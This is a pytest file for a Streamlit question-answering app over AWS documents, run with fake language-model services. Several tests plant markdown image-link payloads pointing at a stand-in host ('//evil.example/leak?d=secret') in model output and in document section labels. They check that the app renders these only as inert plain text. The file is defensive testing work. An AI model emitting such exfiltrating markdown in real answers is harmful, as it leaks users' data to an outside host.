"""Drives the real Streamlit script headlessly (streamlit.testing) with fake services."""
from contextlib import nullcontext
from pathlib import Path

import pytest
import streamlit as st
from streamlit.testing.v1 import AppTest

import app.services as services_module
from app.services import AppServices
from rag.llm import GenerationError
from tests.fakes import QUOTE_S1, FakeGenerator

SCRIPT = str(Path(__file__).resolve().parent.parent / "app" / "streamlit_app.py")
GOOD = {"sufficient_evidence": True, "answer": "Security is shared between AWS and the customer [S1].",
        "used_sources": ["S1"], "evidence": [{"label": "S1", "quote": QUOTE_S1}]}


@pytest.fixture
def make_app(corpus, monkeypatch):
    def build(generator):
        st.cache_resource.clear()
        monkeypatch.setattr(services_module, "build_services", lambda: AppServices(
            lambda: nullcontext(corpus.db), corpus.embedder, corpus.collection, generator))
        at = AppTest.from_file(SCRIPT, default_timeout=30)
        at.run()
        assert not at.exception
        return at

    return build


def ask(at, text):
    at.text_area(key="question").set_value(text)
    next(b for b in at.button if b.label == "Ask").click()
    at.run()
    return at


def test_answer_with_citations_and_sources(make_app):
    at = ask(make_app(FakeGenerator(GOOD)), "shared responsibility model security AWS")
    assert not at.exception
    assert any("shared between AWS" in t.value for t in at.text)
    labels = [e.label for e in at.expander]
    assert any(lab.startswith("[S1] Security Doc") and "page 1" in lab for lab in labels)
    assert [m.label for m in at.metric] == ["Retrieval", "End to end", "Model"]


def test_unsupported_question_shows_safe_message_and_no_citations(make_app):
    refusal = {"sufficient_evidence": False, "answer": "", "used_sources": []}
    at = ask(make_app(FakeGenerator(refusal)), "Does AWS guarantee employment?")
    assert any("could not find enough information" in i.value for i in at.info)
    assert not any(e.label.startswith("[S") for e in at.expander)


def test_fabricated_citation_is_flagged_to_the_user(make_app):
    raw = {**GOOD, "answer": "Shared [S1] and invented [S9].", "used_sources": ["S1", "S9"]}
    at = ask(make_app(FakeGenerator(raw)), "shared responsibility model security AWS")
    assert any("S9" in w.value for w in at.warning)


def test_model_output_is_never_rendered_as_markdown(make_app):
    """Reference-style image + protocol-relative URL slips past regex sanitizing; plain-text rendering is the defense."""
    payload = "Fact [S1].\n\n![x][r]\n\n[r]: //evil.example/leak?d=secret"
    at = ask(make_app(FakeGenerator({**GOOD, "answer": payload})), "shared responsibility model security AWS")
    assert any("evil.example" in t.value for t in at.text)  # shown as inert text
    assert not any("evil.example" in m.value for m in at.markdown)  # never passed to the markdown renderer
    assert not any("evil.example" in w.value for w in at.warning)


def test_exact_quotes_and_verification_are_shown(make_app):
    at = ask(make_app(FakeGenerator(GOOD)), "shared responsibility model security AWS")
    assert any(s.value == "Exact text from the documents" for s in at.subheader)
    assert any(QUOTE_S1 in t.value for t in at.text)
    assert any("Security Doc" in t.value and "page 1" in t.value for t in at.text)
    assert any("cited passages support this answer" in c.value for c in at.caption)


def test_pdf_derived_section_labels_never_reach_markdown_widgets(make_app, corpus):
    """Section labels come from document text; a markdown image in one must not be rendered anywhere."""
    corpus.db.execute("UPDATE document_chunks SET section_label = '![x](https://evil.example/leak) **bold**'")
    at = ask(make_app(FakeGenerator(GOOD)), "shared responsibility model security AWS")
    rendered = [m.value for m in at.markdown] + [c.value for c in at.caption] + [e.label for e in at.expander]
    assert not any("evil.example" in value for value in rendered)
    assert any("evil.example" in t.value for t in at.text)  # still visible, as inert plain text


def test_partial_support_warns_and_lists_unsupported_claims_as_plain_text(make_app):
    verdict = {"verdict": "partially_supported", "unsupported_claims": ["claim **bold** [x](https://evil.example)"], "reason": ""}
    at = ask(make_app(FakeGenerator(GOOD, verification=verdict)), "shared responsibility model security AWS")
    assert any("partly supported" in w.value for w in at.warning)
    assert any("Not supported:" in t.value and "evil" not in t.value for t in at.text)
    assert not any("evil" in m.value for m in at.markdown)


def test_withheld_answer_shows_the_reason(make_app):
    verdict = {"verdict": "unsupported", "unsupported_claims": [], "reason": "only a link list"}
    at = ask(make_app(FakeGenerator(GOOD, verification=verdict)), "shared responsibility model security AWS")
    assert any("could not find enough information" in i.value for i in at.info)
    assert any("second check found" in c.value for c in at.caption)
    assert not any(s.value == "Exact text from the documents" for s in at.subheader)


def test_verification_can_be_turned_off_in_the_ui(make_app):
    gen = FakeGenerator(GOOD, verification={"verdict": "unsupported", "unsupported_claims": [], "reason": ""})
    at = make_app(gen)
    next(c for c in at.sidebar.checkbox if c.label.startswith("Verify answers")).uncheck()
    ask(at, "shared responsibility model security AWS")
    assert gen.verify_calls == [] and any("Verification was turned off" in c.value for c in at.caption)


def test_long_questions_show_the_rewritten_queries_and_can_opt_out(make_app):
    long_q = "shared responsibility model security AWS " + " ".join(["please"] * 30)
    gen = FakeGenerator(GOOD, rewritten=["responsibility split security"])
    at = ask(make_app(gen), long_q)
    assert len(gen.rewrite_calls) == 1
    assert any(e.label.startswith("Also searched for") for e in at.expander)
    assert any("responsibility split security" in t.value for t in at.text)

    gen2 = FakeGenerator(GOOD, rewritten=["responsibility split security"])
    at2 = make_app(gen2)
    next(c for c in at2.sidebar.checkbox if c.label.startswith("Rewrite long")).uncheck()
    ask(at2, long_q)
    assert gen2.rewrite_calls == []


def test_multiple_choice_question_shows_the_best_supported_option(make_app):
    import re

    class ChoiceGenerator(FakeGenerator):
        def generate(self, system, user):
            label = next(lab for lab, body in re.findall(r'<passage id="(S\d+)"[^>]*>\n([^<]*)', user) if "divides security" in body)
            self.response = {"sufficient_evidence": True, "answer": f"B. The shared responsibility model [{label}]",
                             "used_sources": [label], "choice": "B", "explanation": f"Duties are divided [{label}].",
                             "evidence": [{"label": label, "quote": QUOTE_S1}]}
            return super().generate(system, user)

    at = make_app(ChoiceGenerator())
    at.sidebar.radio[0].set_value("keyword")  # deterministic retrieval with the toy corpus
    ask(at, "Which concept divides security duties between AWS and the customer? "
            "A. Auto Scaling B. The shared responsibility model C. Reserved Instances D. Spot Instances")
    assert any(t.value == "Best-supported option: B. The shared responsibility model" for t in at.text)
    assert any("Duties are divided" in t.value for t in at.text)
    assert any(QUOTE_S1 in t.value for t in at.text)


def test_vague_question_gets_a_clarifying_question_in_the_ui(make_app):
    gen = FakeGenerator(GOOD)
    at = ask(make_app(gen), "How much does it cost?")
    assert any("could not find enough information" in i.value for i in at.info)
    assert any("too broad" in c.value for c in at.caption)
    assert any(t.value == "To help you, I need to know: Which AWS service or topic do you mean?" for t in at.text)
    assert gen.calls == []  # nothing was searched or generated


def test_question_is_logged_by_default(make_app, corpus):
    ask(make_app(FakeGenerator(GOOD)), "shared responsibility model security AWS")
    assert corpus.db.execute("SELECT count(*) FROM questions").fetchone()[0] == 1


def test_logging_can_be_disabled(make_app, corpus):
    at = make_app(FakeGenerator(GOOD))
    next(c for c in at.sidebar.checkbox if c.label.startswith("Save this question")).uncheck()
    ask(at, "shared responsibility model security AWS")
    assert corpus.db.execute("SELECT count(*) FROM questions").fetchone()[0] == 0


def test_empty_question_warns(make_app):
    at = ask(make_app(FakeGenerator(GOOD)), "   ")
    assert any("type a question" in w.value for w in at.warning)


def test_model_outage_shows_visible_error_without_secrets(make_app):
    err = GenerationError("language model request failed (AuthenticationError)")
    at = ask(make_app(FakeGenerator(error=err)), "shared responsibility model security AWS")
    assert any("language model is unavailable" in e.value for e in at.error)
    assert not any("sk-" in e.value for e in at.error)


def test_database_outage_shows_visible_error(corpus, monkeypatch):
    import psycopg

    def boom():
        raise psycopg.OperationalError("password=SECRET123")

    st.cache_resource.clear()
    monkeypatch.setattr(services_module, "build_services", lambda: AppServices(
        boom, corpus.embedder, corpus.collection, FakeGenerator(GOOD)))
    at = AppTest.from_file(SCRIPT, default_timeout=30)
    at.run()
    ask(at, "anything")
    assert any("database is unavailable" in e.value for e in at.error)
    assert not any("SECRET123" in e.value for e in at.error)


def test_keyword_method_and_example_buttons(make_app):
    at = make_app(FakeGenerator(GOOD))
    at.sidebar.radio[0].set_value("keyword")
    ask(at, "shared responsibility model security AWS")
    assert any("keyword score" in c.value for c in at.caption)
